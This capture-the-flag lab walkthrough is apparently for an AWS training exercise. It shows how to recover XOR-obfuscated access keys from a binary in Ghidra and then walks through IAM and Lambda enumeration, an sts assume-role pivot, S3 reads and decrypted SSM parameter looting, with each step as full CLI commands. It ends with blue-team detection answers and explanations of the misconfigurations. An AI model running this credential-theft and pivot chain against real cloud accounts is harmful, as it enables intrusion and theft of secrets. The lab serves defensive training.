# Full walkthrough (SPOILERS)

Names below use `<lab>` for the deployment prefix (for example `ctflab-a1b2c3`).

## Stage 1: Ghidra

1. `entry` → `__libc_start_main(main, ...)`. Rename `main`.
2. `main` checks `argv[1]` against `--version`, then calls a helper that
   XOR-decodes a 6-byte array and `strcmp`s it. Decoded, it's `--diag`.
3. The default path calls `sync_telemetry`, which runs the same 4-byte XOR
   decoder (`out[i] = in[i] ^ XK[i & 3]`) on three 20-byte arrays:
   the access key ID, secret half A, and secret half B. Then it `memcpy`s
   A followed by B.
4. Decode them with Ghidra's byte viewer, a script
   (`solutions/ghidra_scripts/RecoverUpdaterKey.py`), or the raw solver:

```bash
python3 -I solutions/extract_keys.py challenge/build/pk-updater
```

   The solver prints both orderings of the halves. The decompiler tells you
   which one is right (A then B). The wrong order fails with
   `SignatureDoesNotMatch`.

5. Flag 1: `./challenge/build/pk-updater --diag`, or read `build_tag`, which
   writes the flag one byte at a time in shuffled order.

## Stage 2: enumeration

```bash
aws configure --profile leaked
aws sts get-caller-identity --profile leaked
aws iam get-user --profile leaked                       # user is /svc/<lab>-svc-updater
aws iam list-user-policies --user-name <lab>-svc-updater --profile leaked
aws iam get-user-policy --user-name <lab>-svc-updater --policy-name updater-runtime --profile leaked
aws lambda list-functions --profile leaked
aws lambda get-function --function-name <lab>-telemetry-sync --profile leaked > fn.json
jq -r .Configuration.Environment.Variables fn.json       # BUILD_TAG = flag 2
curl -s -o code.zip "$(jq -r .Code.Location fn.json)" && unzip -p code.zip handler.py
```

## Stage 3: pivot

```bash
eval "$(aws sts assume-role --profile leaked \
  --role-arn "$(jq -r .Configuration.Environment.Variables.AUDIT_ROLE_ARN fn.json)" \
  --external-id "$(jq -r .Configuration.Environment.Variables.AUDIT_EXTERNAL_ID fn.json)" \
  --role-session-name telemetry-sync-debug \
  --query 'Credentials.[AccessKeyId,SecretAccessKey,SessionToken]' --output text \
  | awk '{print "export AWS_ACCESS_KEY_ID="$1" AWS_SECRET_ACCESS_KEY="$2" AWS_SESSION_TOKEN="$3}')"
unset AWS_PROFILE
B=$(jq -r .Configuration.Environment.Variables.REPORT_BUCKET fn.json)
aws s3 ls "s3://$B" --recursive
aws s3 cp "s3://$B/reports/2026/q4/incident-notes.txt" -     # flag 3
```

## Stage 4: loot

```bash
aws ssm describe-parameters
aws ssm get-parameters-by-path --path /<lab>/ --recursive --with-decryption \
  --query 'Parameters[].[Name,Value]' --output text          # flag 4
unset AWS_ACCESS_KEY_ID AWS_SECRET_ACCESS_KEY AWS_SESSION_TOKEN
```

## Blue team answers (how to get them)

| Q | Query |
|---|---|
| 1–3 | D1, or `jq-hunts.sh` section 1 |
| 4 | D2. `GetFunction20150331v2` means the code URL was issued. `GetFunctionConfiguration*` alone means config only. |
| 5 | D3. `requestParameters.roleSessionName` and `externalId` are both logged. |
| 6–8 | D4 (the join on `responseElements.credentials.accessKeyId`) |
| 9 | D4's `minutes_to_first_use`, plus the gap from D1's first event to D5 |

`GetCallerIdentity` can show up as issued by the user itself, which makes it
the classic "first call" of a leaked key.

## Why each misconfiguration matters

- **Key in binary:** anything shipped is public. Use short-lived credentials
  issued at runtime.
- **Self-readable policy:** handy for operations, and a free map for an attacker.
  `iam:GetUserPolicy` on yourself is rarely needed by workloads.
- **Lambda env vars:** visible to anyone with `GetFunction` or
  `GetFunctionConfiguration`.
- **ExternalId as a shared secret:** it exists for the confused-deputy problem
  with third parties, not as a password between your own principals.
- **Decrypt via SSM:** SecureString only protects data at rest. IAM decides who
  can read it.
